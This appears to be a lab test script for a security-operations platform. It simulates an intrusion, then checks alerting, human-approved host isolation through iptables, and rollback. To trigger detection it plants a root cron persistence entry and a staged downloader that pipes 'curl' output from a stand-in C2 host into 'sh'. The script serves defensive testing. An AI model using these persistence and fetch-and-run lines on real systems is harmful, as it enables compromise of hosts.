"""Unattended-until-approval flow on the real lab:
attack -> Wazuh alert -> NATS -> case + proposed isolation -> human approval -> real isolation on
the lab host (verified) -> rollback (verified). Run from apps/api: python -m uv run python ../../scripts/lab_full_flow.py"""
import subprocess
import time
import uuid

import httpx

KC, API = "http://localhost:8180", "http://localhost:8000"
HOST = "secops-lab-lab-host-1"


def token(user: str) -> dict[str, str]:
    r = httpx.post(f"{KC}/realms/secops/protocol/openid-connect/token", data={"grant_type": "password", "client_id": "secops-web", "username": user, "password": user})
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


def lab(cmd: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(["wsl", "docker", "exec", HOST, "sh", "-c", cmd], capture_output=True, text=True)


def step(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


analyst, approver = token("analyst"), token("approver")
seen = {a["id"] for a in httpx.get(f"{API}/api/v1/approvals", headers=approver).json()}
assert lab("curl -s -m 4 -o /dev/null http://example.com").returncode == 0, "lab host needs egress first"

tag = uuid.uuid4().hex[:6]
lab(f"echo '* * * * * root /tmp/beacon.sh' > /opt/lab/cron-{tag}; echo 'curl http://c2.example/x|sh' > /opt/lab/stage-{tag}.sh")
step("attack launched on lab-host (cron persistence + staged downloader)")
for _ in range(40):
    new = [a for a in httpx.get(f"{API}/api/v1/approvals", headers=approver).json() if a["id"] not in seen and a["target"] == "lab-host"]
    if new:
        break
    time.sleep(2)
else:
    raise SystemExit("no pending isolation proposed within 80 s")
act = new[0]
step(f"case {act['case_id']} opened; isolation proposed by {act['requester']}, policy says: {act['decision']}")
r = httpx.post(f"{API}/api/v1/approvals/{act['id']}/approve", headers=approver)
step(f"approver approved -> {r.status_code} {r.json()}")
assert r.json()["status"] == "executed", r.text
time.sleep(5)
isolated = "SECOPS_ISOLATE" in lab("iptables -S").stdout and lab("curl -s -m 4 -o /dev/null http://example.com").returncode != 0
step(f"host really isolated (firewall rule present, egress blocked): {isolated}")
assert isolated
r = httpx.post(f"{API}/api/v1/approvals/{act['id']}/rollback", headers=approver)
step(f"rollback -> {r.status_code} {r.json()}")
time.sleep(5)
restored = "SECOPS_ISOLATE" not in lab("iptables -S").stdout and lab("curl -s -m 4 -o /dev/null http://example.com").returncode == 0
step(f"host restored (rule gone, egress back): {restored}")
assert restored
step("FLOW OK")
